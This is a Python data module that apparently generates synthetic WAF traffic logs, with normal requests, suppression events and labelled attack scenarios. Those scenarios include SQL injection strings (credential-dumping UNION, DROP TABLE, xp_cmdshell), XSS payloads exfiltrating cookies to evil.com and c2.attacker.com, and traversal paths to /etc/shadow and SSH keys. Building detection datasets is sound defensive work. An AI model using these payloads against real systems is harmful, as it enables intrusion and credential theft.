import random
from dataclasses import dataclass


@dataclass
class Service:
    name: str
    ip: str
    port: int
    dst_ip: str
    dst_port: int


SERVICES = [
    Service("corp-website",    "10.3.0.2",  443, "192.168.10.5",  80),
    Service("api-gateway",     "10.3.0.3",  443, "192.168.20.10", 8080),
    Service("admin-portal",    "10.3.0.4",  443, "192.168.30.5",  443),
    Service("payment-service", "10.3.0.5",  443, "192.168.40.7",  443),
    Service("auth-service",    "10.3.0.6",  443, "192.168.50.3",  8443),
    Service("customer-portal", "10.3.0.7",  80,  "192.168.60.2",  80),
    Service("dev-portal",      "10.3.0.8",  443, "192.168.70.9",  3000),
    Service("shop-frontend",   "10.3.0.9",  443, "192.168.80.4",  80),
]

COUNTRIES = [
    "US", "CN", "RU", "DE", "GB", "FR", "BR", "IN", "CA", "AU",
    "NL", "JP", "KR", "UA", "PL", "IT", "ES", "MX", "SG", "SE",
    "NG", "ZA", "IR", "TR", "ID",
]

HTTP_METHODS_WEIGHTED = (
    ["GET"] * 50 + ["POST"] * 30 + ["PUT"] * 8 +
    ["DELETE"] * 5 + ["PATCH"] * 5 + ["HEAD"] * 1 + ["OPTIONS"] * 1
)

CONTENT_TYPES = [
    "text/html; charset=utf-8",
    "application/json",
    "application/x-www-form-urlencoded",
    "multipart/form-data",
    "text/plain",
    "application/xml",
    "application/octet-stream",
]

STATUS_CODES_NORMAL = (
    [200] * 60 + [301] * 4 + [302] * 4 + [304] * 4 +
    [400] * 5 + [401] * 5 + [403] * 3 + [404] * 10 + [500] * 4 + [503] * 1
)

STATUS_CODES_BLOCKED = [403] * 70 + [400] * 20 + [429] * 10

USER_AGENTS_LEGITIMATE = [
    # Chrome — Windows
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 11.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    # Chrome — macOS
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 13_6_4) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
    # Chrome — Linux
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    # Chrome — Android
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 12; Redmi Note 11) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Mobile Safari/537.36",
    # Firefox — Windows
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:124.0) Gecko/20100101 Firefox/124.0",
    # Firefox — Linux
    "Mozilla/5.0 (X11; Linux x86_64; rv:151.0) Gecko/20100101 Firefox/151.0",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:123.0) Gecko/20100101 Firefox/123.0",
    # Firefox — macOS
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14.4; rv:125.0) Gecko/20100101 Firefox/125.0",
    # Safari — macOS
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4_1) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4.1 Safari/605.1.15",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 13_6_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    # Safari — iPhone
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_7_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1",
    # Safari — iPad
    "Mozilla/5.0 (iPad; CPU OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
    # Edge — Windows
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 Edg/124.0.0.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36 Edg/123.0.0.0",
    # Opera
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 OPR/110.0.0.0",
    # Samsung Internet
    "Mozilla/5.0 (Linux; Android 14; SAMSUNG SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) SamsungBrowser/24.0 Chrome/117.0.0.0 Mobile Safari/537.36",
    # Brave
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 Brave/1.65",
    # Common bots/crawlers (legitimate)
    "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
    "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)",
    "facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)",
    "Twitterbot/1.0",
    "LinkedInBot/1.0 (compatible; Mozilla/5.0; Apache-HttpClient +http://www.linkedin.com)",
    "Slackbot-LinkExpanding 1.0 (+https://api.slack.com/robots)",
]

USER_AGENTS_MALICIOUS = [
    "sqlmap/1.7.8#stable (https://sqlmap.org)",
    "Nikto/2.1.6",
    "WPScan v3.8.25 (https://wpscan.com/wordpress-security-scanner)",
    "Acunetix Web Vulnerability Scanner/14",
    "DirBuster-1.0-RC1",
]

USER_AGENT_UNKNOWN = "Unknown"

REFERERS = [
    "https://www.google.com/",
    "https://www.bing.com/",
    "https://duckduckgo.com/",
    "https://www.facebook.com/",
    "https://twitter.com/",
    "https://www.linkedin.com/",
    "https://www.reddit.com/",
    "-",
    "",
    "https://www.youtube.com/",
    "https://news.ycombinator.com/",
]

COOKIES = [
    "sessionId=a1b2c3d4e5f6; Path=/; Secure; HttpOnly",
    "auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c; Path=/; HttpOnly",
    "PHPSESSID=3vif3k7k2e4v0u25ls8i4rn8u5; Path=/; HttpOnly",
    "user_pref=theme=dark; analytics=true; lang=en",
    "",
    "csrftoken=abc123def456; session=xyz789uvw012; remember_me=1",
    "tracking_id=t_9f2a3b4c; visited=true; Path=/",
]

NORMAL_URLS = [
    "/",
    "/home",
    "/about",
    "/contact",
    "/products",
    "/services",
    "/login",
    "/register",
    "/dashboard",
    "/profile",
    "/settings",
    "/api/v1/users",
    "/api/v1/products",
    "/api/v1/orders",
    "/api/v1/search",
    "/static/main.css",
    "/static/app.js",
    "/favicon.ico",
    "/blog",
    "/blog/post/1",
    "/blog/post/2",
    "/sitemap.xml",
    "/robots.txt",
    "/health",
    "/api/v2/data",
    "/checkout",
    "/cart",
    "/account/orders",
]


@dataclass
class AttackScenario:
    category: str
    url: str
    details_template: str
    method: str = "GET"
    status_code: int = 403

    def get_details(self) -> str:
        return self.details_template.format(count=random.randint(15, 150))


ATTACK_SCENARIOS: dict[str, list[AttackScenario]] = {
    "SQL_INJECTION": [
        AttackScenario(
            category="SQL_INJECTION",
            url="/search?q=1' OR '1'='1--",
            details_template="SQL injection detected in parameter 'q': boolean-based blind injection payload \"1' OR '1'='1--\" bypasses WHERE clause evaluation",
            method="GET",
        ),
        AttackScenario(
            category="SQL_INJECTION",
            url="/api/v1/users?id=1 UNION SELECT username,password,NULL FROM users--",
            details_template="SQL injection detected in parameter 'id': UNION-based injection enumerating credentials from users table",
            method="GET",
        ),
        AttackScenario(
            category="SQL_INJECTION",
            url="/login",
            details_template="SQL injection detected in POST body parameter 'username': value \"admin'--\" truncates password check and bypasses authentication",
            method="POST",
        ),
        AttackScenario(
            category="SQL_INJECTION",
            url="/products?category=1'; DROP TABLE products;--",
            details_template="SQL injection detected in parameter 'category': destructive DDL statement DROP TABLE found in payload",
            method="GET",
        ),
        AttackScenario(
            category="SQL_INJECTION",
            url="/api/v1/data?filter=1' AND SLEEP(5)--",
            details_template="SQL injection detected in parameter 'filter': time-based blind injection using SLEEP() to confirm SQL execution",
            method="GET",
        ),
        AttackScenario(
            category="SQL_INJECTION",
            url="/report?id=1 AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--",
            details_template="SQL injection detected in parameter 'id': error-based injection enumerating database schema via information_schema",
            method="GET",
        ),
        AttackScenario(
            category="SQL_INJECTION",
            url="/api/v1/items?sort=name'; EXEC xp_cmdshell('whoami');--",
            details_template="SQL injection detected in parameter 'sort': stacked query attempting OS command execution via xp_cmdshell",
            method="GET",
        ),
    ],
    "CROSS_SITE_SCRIPTING": [
        AttackScenario(
            category="CROSS_SITE_SCRIPTING",
            url="/search?q=<script>document.location='https://evil.com/?c='+document.cookie</script>",
            details_template="XSS payload detected in parameter 'q': script tag with cookie-stealing payload exfiltrating session data to attacker-controlled domain",
            method="GET",
        ),
        AttackScenario(
            category="CROSS_SITE_SCRIPTING",
            url="/comment?text=<img src=x onerror=alert(document.domain)>",
            details_template="XSS payload detected in parameter 'text': img tag with onerror event handler executing arbitrary JavaScript in victim browser",
            method="GET",
        ),
        AttackScenario(
            category="CROSS_SITE_SCRIPTING",
            url="/profile",
            details_template="Stored XSS payload in POST body parameter 'bio': SVG onload event handler fetching attacker-controlled resource with encoded cookie data",
            method="POST",
        ),
        AttackScenario(
            category="CROSS_SITE_SCRIPTING",
            url="/api/v1/message?body=<svg/onload=fetch('https://c2.attacker.com/?d='+btoa(document.cookie))>",
            details_template="XSS payload detected in parameter 'body': SVG onload handler base64-encoding and exfiltrating cookies to C2 server",
            method="GET",
        ),
        AttackScenario(
            category="CROSS_SITE_SCRIPTING",
            url="/feedback?msg=<iframe src=javascript:alert(1)>",
            details_template="XSS payload detected in parameter 'msg': iframe tag with javascript: URI scheme executing arbitrary code in document context",
            method="GET",
        ),
        AttackScenario(
            category="CROSS_SITE_SCRIPTING",
            url="/search?q=%3Cscript%3Eeval(atob('ZmV0Y2goJ2h0dHBzOi8vZXZpbC5jb20nKQ=='))%3C/script%3E",
            details_template="XSS payload detected in parameter 'q': URL-encoded script tag executing base64-obfuscated JavaScript to evade simple string matching",
            method="GET",
        ),
        AttackScenario(
            category="CROSS_SITE_SCRIPTING",
            url="/user/update",
            details_template="XSS payload in POST body parameter 'display_name': DOM-based XSS via innerHTML assignment with event handler injecting keylogger script",
            method="POST",
        ),
    ],
    "DIRECTORY_TRAVERSAL": [
        AttackScenario(
            category="DIRECTORY_TRAVERSAL",
            url="/download?file=../../../../etc/passwd",
            details_template="Directory traversal detected in parameter 'file': path traversal sequence '../../../../' attempting to read /etc/passwd system credential file",
            method="GET",
        ),
        AttackScenario(
            category="DIRECTORY_TRAVERSAL",
            url="/static/../../../etc/shadow",
            details_template="Directory traversal detected in URL path: traversal sequence '../../../' attempting to access /etc/shadow hashed password store",
            method="GET",
        ),
        AttackScenario(
            category="DIRECTORY_TRAVERSAL",
            url="/api/file?path=..%2F..%2F..%2Fetc%2Fpasswd",
            details_template="Directory traversal detected in parameter 'path': URL-encoded traversal sequence '..%2F..%2F..%2F' attempting to access /etc/passwd",
            method="GET",
        ),
        AttackScenario(
            category="DIRECTORY_TRAVERSAL",
            url="/images?src=....//....//....//etc/passwd",
            details_template="Directory traversal detected in parameter 'src': obfuscated traversal sequence '....//....//....//'' designed to bypass naive ../ filter",
            method="GET",
        ),
        AttackScenario(
            category="DIRECTORY_TRAVERSAL",
            url="/load?template=../../../proc/self/environ",
            details_template="Directory traversal detected in parameter 'template': traversal targeting /proc/self/environ to enumerate process environment variables and secrets",
            method="GET",
        ),
        AttackScenario(
            category="DIRECTORY_TRAVERSAL",
            url="/view?page=....%2F....%2F....%2Fetc%2Fssh%2Fssh_host_rsa_key",
            details_template="Directory traversal detected in parameter 'page': encoded traversal attempting to exfiltrate SSH private key from /etc/ssh/",
            method="GET",
        ),
        AttackScenario(
            category="DIRECTORY_TRAVERSAL",
            url="/export?report=..\\..\\..\\windows\\win.ini",
            details_template="Directory traversal detected in parameter 'report': Windows-style backslash traversal attempting to read win.ini system configuration file",
            method="GET",
        ),
    ],
    "BRUTE_FORCE": [
        AttackScenario(
            category="BRUTE_FORCE",
            url="/login",
            details_template="Brute force detected: {count} failed authentication attempts from same source IP within 60 seconds against /login endpoint",
            method="POST",
            status_code=429,
        ),
        AttackScenario(
            category="BRUTE_FORCE",
            url="/admin",
            details_template="Credential stuffing detected: {count} requests with rotating username/password pairs from same IP against /admin in 120 seconds",
            method="POST",
            status_code=429,
        ),
        AttackScenario(
            category="BRUTE_FORCE",
            url="/wp-login.php",
            details_template="Brute force detected: automated WordPress login attempts, {count} POST requests in 90 seconds with password dictionary rotation",
            method="POST",
            status_code=403,
        ),
        AttackScenario(
            category="BRUTE_FORCE",
            url="/api/v1/auth/token",
            details_template="API brute force detected: {count} token generation requests from same source IP in 30 seconds, exceeds threshold of 10/min",
            method="POST",
            status_code=429,
        ),
        AttackScenario(
            category="BRUTE_FORCE",
            url="/admin/login",
            details_template="Brute force detected: {count} failed login attempts with common admin credential pairs (admin/admin, admin/password, root/root) against /admin/login",
            method="POST",
            status_code=403,
        ),
        AttackScenario(
            category="BRUTE_FORCE",
            url="/api/v2/auth/signin",
            details_template="Distributed brute force detected: {count} failed signin attempts across {count} distinct source IPs coordinating against same user account",
            method="POST",
            status_code=429,
        ),
    ],
}

ALL_ATTACK_CATEGORIES = list(ATTACK_SCENARIOS.keys())


@dataclass
class SuppressScenario:
    trigger: str        # "SERVER_ERROR" | "SENSITIVE_HEADER"
    suppress_reason: str
    # Traffic log status code: SERVER_ERROR → 404 (WAF masks 5xx), SENSITIVE_HEADER → 200
    client_status_code: int = 200


SUPPRESS_SCENARIOS: list[SuppressScenario] = [
    # ── SERVER_ERROR: WAF masks 5xx, client receives 404 ──────────────────────
    SuppressScenario(
        trigger="SERVER_ERROR",
        suppress_reason="Backend returned HTTP 500 Internal Server Error; WAF suppressed response and returned 404 to prevent stack trace disclosure",
        client_status_code=404,
    ),
    SuppressScenario(
        trigger="SERVER_ERROR",
        suppress_reason="Backend returned HTTP 502 Bad Gateway with debug body; WAF suppressed response and returned 404 to prevent infrastructure detail exposure",
        client_status_code=404,
    ),
    SuppressScenario(
        trigger="SERVER_ERROR",
        suppress_reason="Backend returned HTTP 503 Service Unavailable with internal error message; WAF suppressed response and returned 404",
        client_status_code=404,
    ),
    SuppressScenario(
        trigger="SERVER_ERROR",
        suppress_reason="Backend returned HTTP 500 with full Java stack trace in body; WAF suppressed response and returned 404 to prevent application internals disclosure",
        client_status_code=404,
    ),
    # ── SENSITIVE_HEADER: WAF strips header, original status preserved ────────
    SuppressScenario(
        trigger="SENSITIVE_HEADER",
        suppress_reason="Sensitive response header suppressed: 'X-Powered-By: PHP/8.1.12' removed to prevent technology fingerprinting",
    ),
    SuppressScenario(
        trigger="SENSITIVE_HEADER",
        suppress_reason="Sensitive response header suppressed: 'Server: Apache/2.4.51 (Ubuntu)' removed to prevent server version disclosure",
    ),
    SuppressScenario(
        trigger="SENSITIVE_HEADER",
        suppress_reason="Sensitive response header suppressed: 'X-AspNet-Version: 4.0.30319' removed to prevent .NET runtime version fingerprinting",
    ),
    SuppressScenario(
        trigger="SENSITIVE_HEADER",
        suppress_reason="Sensitive response header suppressed: 'X-Generator: Drupal 10 (https://www.drupal.org)' removed to prevent CMS version disclosure",
    ),
    SuppressScenario(
        trigger="SENSITIVE_HEADER",
        suppress_reason="Sensitive response header suppressed: 'X-Debug-Token: abc123def456' removed to prevent debug session token leakage",
    ),
    SuppressScenario(
        trigger="SENSITIVE_HEADER",
        suppress_reason="Sensitive response header suppressed: 'X-Runtime: Ruby/3.2.0' with internal path removed to prevent runtime and path disclosure",
    ),
]
